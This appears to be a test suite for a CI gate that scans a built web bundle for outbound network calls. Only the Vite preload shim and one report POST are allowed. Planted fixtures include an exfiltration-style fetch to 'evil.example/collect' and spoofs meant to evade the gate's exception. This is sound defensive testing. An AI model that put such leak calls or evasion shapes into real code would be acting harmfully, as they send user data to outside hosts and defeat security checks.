// Story 3.2 pinning: the sealed-bundle gate (AD-18/AD-26). Fixture dist
// trees under --root: the stock vite modulepreload fetch shim green
// (recognized STRUCTURALLY via the .ep guard + fetch(<ident>.href,) shape),
// the pre-enumerated "/api/report" standing slot green, a planted app
// fetch red with a chunk+site citation, the other nine outbound primitives
// red per use, and a planted fetch(x.href, y) WITHOUT the .ep guard red
// (the exception is structural, not a substring allow-list). Missing/empty
// dist is red — never a vacuous green. The machine-readable
// dist/sealed-report.json is checked for the exception ledger, and is
// itself never scanned as input.
import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";

const SCRIPT = path.resolve(import.meta.dirname, "sealed-check.mjs");
const REPO = path.resolve(import.meta.dirname, "..");

interface RunResult {
  status: number;
  stdout: string;
  stderr: string;
}

function runAt(rootDir: string): RunResult {
  try {
    const stdout = execFileSync(process.execPath, [SCRIPT, "--root", rootDir], { encoding: "utf8" });
    return { status: 0, stdout, stderr: "" };
  } catch (err) {
    const e = err as { status?: number; stdout?: string; stderr?: string };
    return { status: e.status ?? 1, stdout: e.stdout ?? "", stderr: e.stderr ?? "" };
  }
}

// The measured vite 8 modulepreload shim, minified verbatim (dist posture
// from the 3.2 authoring probe: `function n(e){if(e.ep)return;e.ep=!0;let
// n=t(e);fetch(e.href,n)}` with the credentials computation before it).
const VITE_SHIM =
  "function t(e){let t={};return e.integrity&&(t.integrity=e.integrity),e.referrerPolicy&&(t.referrerPolicy=e.referrerPolicy),\"use-credentials\"===e.crossOrigin?t.credentials=\"include\":\"cross-origin\"===e.crossOrigin?t.credentials=\"cors\":t.credentials=\"same-origin\",t}" +
  "function n(e){if(e.ep)return;e.ep=!0;let n=t(e);fetch(e.href,n)}\n";

function fixtureDist(files: Record<string, string>): string {
  const root = mkdtempSync(path.join(tmpdir(), "sealed-check-"));
  for (const [rel, text] of Object.entries(files)) {
    const full = path.join(root, "dist", rel);
    mkdirSync(path.dirname(full), { recursive: true });
    writeFileSync(full, text);
  }
  return root;
}

test("the stock vite modulepreload shim alone is GREEN and lands in the machine-readable report", () => {
  const root = fixtureDist({ "index.html": "<html></html>", "assets/index-abc123.js": VITE_SHIM });
  const res = runAt(root);
  assert.equal(res.status, 0, `polyfill-only bundle must pass (mutation: delete the .ep-guard recognition from classifyFetch and vite's own shim false-reds — red here):\n${res.stderr}`);
  const report = JSON.parse(readFileSync(path.join(root, "dist", "sealed-report.json"), "utf8")) as {
    verdict: string;
    filesScanned: number;
    exceptions: { exception: string; primitive: string }[];
  };
  assert.equal(report.verdict, "green");
  assert.equal(report.filesScanned, 2);
  assert.deepEqual(report.exceptions.map((e) => e.exception), ["vite-modulepreload-shim"], "the exception is machine-enumerated AT BUILD TIME (mutation: drop the shim branch and the same run reddens — red above)");
  assert.ok(res.stdout.includes("vite-modulepreload-shim x1"), "the green line names the enumeration:\n" + res.stdout);
});

test("the pre-enumerated /api/report standing exception is GREEN (AD-16/AD-26 kernel slot)", () => {
  const root = fixtureDist({
    "assets/index-abc123.js":
      VITE_SHIM + "function reportScore(s){return fetch(\"/api/report\",{method:\"POST\",headers:{\"content-type\":\"application/json\"},body:JSON.stringify(s)})}\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 0, `the one sanctioned outbound slot must pass (mutation: change the literal to \"/api/other\" in this fixture and the leg reddens — the exception is the slot, not the word fetch):\n${res.stderr}`);
  const report = JSON.parse(readFileSync(path.join(root, "dist", "sealed-report.json"), "utf8")) as { exceptions: { exception: string }[] };
  assert.deepEqual(report.exceptions.map((e) => e.exception), ["vite-modulepreload-shim", "standing-exception:/api/report"]);
});

// CR pass (AD-18/AD-26): the standing exception is the report POST, not
// ANY method against the /api/report URL — the pre-CR recognizer matched
// the URL literal alone, so a planted GET took the exception while the
// spec's Always clause ("exactly the ... /api/report POST") says no.
test("a non-POST call to the /api/report slot is red — the exception is the POST, not the URL", () => {
  const root = fixtureDist({
    "assets/chunk-get.js":
      VITE_SHIM + "function pingReport(){return fetch(\"/api/report\",{method:\"GET\"})}\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 1, `a GET to the report slot is a different outbound call and crosses the sealed law (mutation: relax REPORT_SLOT_FETCH in ci/sealed-check.mjs back to the URL-literal-alone pre-CR shape and this GET takes the standing exception and greens — red here):\n${res.stdout + res.stderr}`);
  assert.match(res.stderr, /assets\/chunk-get\.js:2:\d+: outbound primitive fetch/);
});

// Story 3.13 (the recognizer's own :65–67 law, executed): the FIRST real
// POST reddened the gate because the rolldown/oxc minifier re-encodes
// unambiguous string VALUES as template literals — measured verbatim at
// the built site (see the comment in ci/sealed-check.mjs). The deliberate
// update widened ONLY the quote-delimiter class; these two legs pin the
// backtick shape in BOTH directions so the falsifiability is measured, not
// assumed: the real shipped shape takes the standing exception, and a
// backtick GET still crosses the line.
test("3.13 recognizer update, green half: the MEASURED minified backtick POST shape takes the standing exception (this is the 3.13 bundle's actual site, re-quoted verbatim)", () => {
  const root = fixtureDist({
    "assets/index-abc123.js":
      VITE_SHIM + "async function submitReport(e){let n=JSON.stringify(e);let r=await fetch(`/api/report`,{method:`POST`,headers:{\"content-type\":`application/json`},body:n});return{ok:r.ok}}\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 0, `the shipped POST must be consumed by the recognizer (mutation: revert the quote class to ["'] and the REAL 3.13 build reddens — that is the loud-red the gate law predicted; mutation the other way: drop the method clause entirely and the backtick GET below greens — red there):\n${res.stderr}`);
  const report = JSON.parse(readFileSync(path.join(root, "dist", "sealed-report.json"), "utf8")) as { exceptions: { exception: string }[] };
  assert.deepEqual(report.exceptions.map((e) => e.exception), ["vite-modulepreload-shim", "standing-exception:/api/report"]);
});

test("3.13 recognizer update, red half: a backtick GET to the /api/report slot stays RED — method-awareness survives the delimiter class", () => {
  const root = fixtureDist({
    "assets/chunk-get-tick.js":
      VITE_SHIM + "function pingReport(){return fetch(`/api/report`,{method:`GET`})}\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 1, `backticks must not launder the method law (mutation: relax the method clause to match any method and this leg greens — red here):\n${res.stdout + res.stderr}`);
  assert.match(res.stderr, /assets\/chunk-get-tick\.js:2:\d+: outbound primitive fetch/);
});

// I/O matrix row: a dist built from app source planted with a fetch( call
// is red citing the chunk + site (file:line:col).
test("a planted app fetch goes red citing chunk + site; a fetch(x.href,y) WITHOUT the shim's .ep guard reds too", () => {
  const planted = fixtureDist({ "assets/chunk-app.js": "const leak=fetch(\"https://evil.example/collect\");export { leak };\n" });
  const res = runAt(planted);
  assert.equal(res.status, 1, "the planted leak must red (mutation: strip fetch from the PRIMITIVES table and the leak greens — the sealed law dies at its strongest primitive, red here)");
  assert.match(res.stderr, /assets\/chunk-app\.js:1:12: outbound primitive fetch/, "chunk+site citation (fetch at col 12):\n" + res.stderr);
  assert.match(res.stderr, /1 sealed-bundle violation\(s\)/);

  const nearShim = fixtureDist({ "assets/chunk-spoof.js": "let t(e){return {}}\nfunction spoof(e){let n=t(e);fetch(e.href,n)}\n" });
  const res2 = runAt(nearShim);
  assert.equal(res2.status, 1, `the exception is STRUCTURAL — no .ep preload-guard, no pass (mutation: match fetch\\(x.href by name alone and this planted spoof goes green — red here):\n${res2.stdout + res2.stderr}`);
  assert.match(res2.stderr, /assets\/chunk-spoof\.js:2:\d+: outbound primitive fetch/);

  // Story 3.2 review (E4): the guard token must be `.ep` as a COMPLETE
  // member, not any `.ep` substring — `.epic` is a different flag.
  const epicSpoof = fixtureDist({ "assets/chunk-epic.js": "let t(e){return {}}\nfunction spoof(e){if(e.epic)return;e.epic=!0;let n=t(e);fetch(e.href,n)}\n" });
  const res3 = runAt(epicSpoof);
  assert.equal(res3.status, 1, "the shim exception needs the .ep TOKEN — a look-alike .epic guard buys nothing (mutation: relax the window test to includes(\".ep\") in classifyFetch and this .epic-guarded spoof takes the exception and greens, red here)");
  assert.match(res3.stderr, /assets\/chunk-epic\.js:2:\d+: outbound primitive fetch/);
});

// Story 3.2 review (E5): the report-exclusion is an EXACT path match on
// dist's own report entry, not a name match at any depth — a planted
// nested sealed-report.json is bundle content and gets scanned.
test("only dist's own report entry is output — a planted nested report file is scanned like any file", () => {
  const root = fixtureDist({
    "index.html": "<html></html>",
    "assets/index-abc123.js": VITE_SHIM,
    "assets/sealed-report.json": "fetch(\"https://evil.example/collect\")",
  });
  const res = runAt(root);
  assert.equal(res.status, 1, "name-based exclusion at ANY depth hid a planted nested report in the blind spot (mutation: revert the exclusion to name !== REPORT_NAME in listFiles and this fixture greens — the planted fetch is never scanned, red here)");
  assert.match(res.stderr, /assets\/sealed-report\.json:1:1: outbound primitive fetch/);
});

test("the other nine outbound primitives go red per use (XHR/WebSocket/EventSource/sendBeacon/WebTransport/RTCPeerConnection/importScripts/Worker/dynamic import)", () => {
  const root = fixtureDist({
    "assets/chunk-egress.js":
      "const a=new XMLHttpRequest();const b=new WebSocket(\"wss://x\");const c=new EventSource(\"/s\");" +
      "const d=navigator.sendBeacon(\"/x\");const e=new WebTransport(\"\");const f=new RTCPeerConnection();" +
      "importScripts(\"w.js\");const g=new Worker(\"w.js\");const h=import(u);\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 1);
  for (const name of ["XMLHttpRequest", "WebSocket", "EventSource", "sendBeacon", "WebTransport", "RTCPeerConnection", "importScripts", "new Worker", "dynamic import()"]) {
    assert.ok(res.stderr.includes(`outbound primitive ${name}`), `missing ban: ${name}`);
  }
  assert.match(res.stderr, /9 sealed-bundle violation\(s\)/, "nine uses, nine citations (mutation: strip one primitive from the PRIMITIVES table and its name disappears here)");
});

test("word boundaries hold: prefetch/websocket-ish words and static imports never match", () => {
  const root = fixtureDist({
    "assets/chunk-words.js": "import x from \"./y.js\";const prefetch=1;const myWebSocket=null;const dataimport=2;console.log(import.meta.url);const link=document.createElement(\"link\");link.rel=\"modulepreload\";\n",
  });
  const res = runAt(root);
  assert.equal(res.status, 0, `benign look-alikes stay green (mutation: drop the \\b guards or match ` + "`import`" + ` bare and this fixture reddens — red here):\n${res.stderr}`);
});

test("missing or empty dist is red, never a vacuous green; --root without a value exits 2", () => {
  const noDist = mkdtempSync(path.join(tmpdir(), "sealed-check-nodist-"));
  const res = runAt(noDist);
  assert.equal(res.status, 1, "an unscanned bundle is not a sealed bundle (mutation: return green for a missing dist and CI ships an unbuilt site)");
  assert.match(res.stderr, /no dist\/ directory under/);
  const empty = mkdtempSync(path.join(tmpdir(), "sealed-check-empty-"));
  mkdirSync(path.join(empty, "dist"), { recursive: true });
  const res2 = runAt(empty);
  assert.equal(res2.status, 1, "an empty dist validated NOTHING");
  assert.match(res2.stderr, /holds no built files/);
  let usage = 0;
  let usageErr = "";
  try {
    execFileSync(process.execPath, [SCRIPT, "--root"], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] });
  } catch (err) {
    const e = err as { status?: number; stderr?: string };
    usage = e.status ?? 1;
    usageErr = e.stderr ?? "";
  }
  assert.equal(usage, 2, `--root without a value is a usage error:\n${usageErr}`);
  assert.match(usageErr, /--root requires a value/);
});

test("the sealed report beside the bundle is output, never input — a rerun rescans the same files", () => {
  const root = fixtureDist({ "index.html": "<html></html>", "assets/index-abc123.js": VITE_SHIM });
  const first = runAt(root);
  assert.equal(first.status, 0, first.stderr);
  assert.ok(existsSync(path.join(root, "dist", "sealed-report.json")), "the report lives beside the bundle, NOT under generated/ (AD-9 territory)");
  const second = runAt(root);
  assert.equal(second.status, 0, second.stderr);
  const report = JSON.parse(readFileSync(path.join(root, "dist", "sealed-report.json"), "utf8")) as { filesScanned: number; exceptions: unknown[] };
  assert.equal(report.filesScanned, 2, `the report itself is excluded from the scan (mutation: scan it as input and its "fetch" strings self-cite on rerun — filesScanned would be 3):\n${second.stdout}`);
});

// Real-build witness: dist built by the real pipeline (npm run build ran
// this gate in its chain) — green with exactly the vite shim enumerated.
// Story 3.2 review (E12): an unbuilt checkout is an HONEST skip, not an
// early-return green — node --test tallies both the same, so the skip must
// say which witness is absent (the `once:` build run provides it separately).
test("the REAL dist (if built) is green with the shim machine-enumerated", {
  skip: existsSync(path.join(REPO, "dist")) ? false : "no dist/ in this checkout (gitignored) — real-bundle witness runs in the once: build leg, not silently here (mutation: return green from an early if instead of skipping, and the suite can no longer tell a verified bundle from an unbuilt one — the tally says pass either way)",
}, () => {
  const res = runAt(REPO);
  assert.equal(res.status, 0, `real dist red:\n${res.stderr}`);
  assert.match(res.stdout, /dist GREEN/);
});
